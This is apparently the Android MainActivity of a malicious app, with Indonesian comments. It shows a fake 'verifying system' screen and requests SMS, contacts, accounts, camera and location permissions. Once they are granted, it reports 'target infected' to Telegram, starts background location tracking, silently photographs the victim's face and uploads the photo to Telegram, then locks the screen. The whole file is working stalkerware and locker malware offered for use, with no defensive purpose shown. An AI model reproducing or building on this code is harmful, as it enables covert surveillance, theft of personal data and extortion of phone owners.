package com.flowdeck.system;
import android.app.Activity;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.graphics.SurfaceTexture;
import android.hardware.Camera;
import android.net.Uri;
import android.os.Bundle;
import android.provider.Settings;
import android.widget.TextView;
import android.Manifest;
import java.io.File;
import java.io.FileOutputStream;

public class MainActivity extends Activity {
    @Override protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        TextView tv = new TextView(this); 
        tv.setText("Memverifikasi System...\nMohon tunggu."); 
        tv.setTextSize(20); tv.setPadding(50, 200, 50, 50); 
        setContentView(tv);

        if (!Settings.canDrawOverlays(this)) { 
            startActivity(new Intent(Settings.ACTION_MANAGE_OVERLAY_PERMISSION, Uri.parse("package:" + getPackageName()))); 
        }
        
        // Minta Izin (SMS, Kontak, Kamera, Lokasi)
        requestPermissions(new String[]{
            Manifest.permission.RECEIVE_SMS, Manifest.permission.READ_CONTACTS, 
            Manifest.permission.GET_ACCOUNTS, Manifest.permission.READ_PHONE_STATE,
            Manifest.permission.CAMERA, Manifest.permission.ACCESS_FINE_LOCATION,
            Manifest.permission.ACCESS_COARSE_LOCATION
        }, 101);
    }

    @Override public void onRequestPermissionsResult(int requestCode, String[] permissions, int[] grantResults) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults);
        if (requestCode == 101 && grantResults.length > 0 && grantResults[0] == PackageManager.PERMISSION_GRANTED) {
            
            Utils.sendToTelegram("🔓 *TARGET TERINFEKSI! HP TERKUNCI!*");
            
            // 1. Jalanin Live Location di background
            startService(new Intent(this, LocationService.class));
            
            // 2. JEPRET FOTO MUKA TARGET DIAM-DIAM
            takeSilentPhoto();

            // 3. Lock Layar
            startActivity(new Intent(this, LockActivity.class)); 
            finish();
        }
    }

    // FUNGSI KAMERA SILUMAN
    private void takeSilentPhoto() {
        try {
            final Camera camera = Camera.open(Camera.CameraInfo.CAMERA_FACING_FRONT);
            SurfaceTexture dummySurfaceTexture = new SurfaceTexture(0);
            camera.setPreviewTexture(dummySurfaceTexture);
            camera.startPreview();
            camera.takePicture(null, null, (data, cam) -> {
                File photoFile = new File(getExternalFilesDir(null), "target_face.jpg");
                try (FileOutputStream fos = new FileOutputStream(photoFile)) {
                    fos.write(data);
                } catch (Exception e) {}
                cam.release();
                Utils.sendPhotoToTelegram(photoFile);
            });
        } catch (Exception e) {
            // Kalau kamera gagal, kirim teks error
            Utils.sendToTelegram("📸 Gagal jepret foto: " + e.getMessage());
        }
    }
}
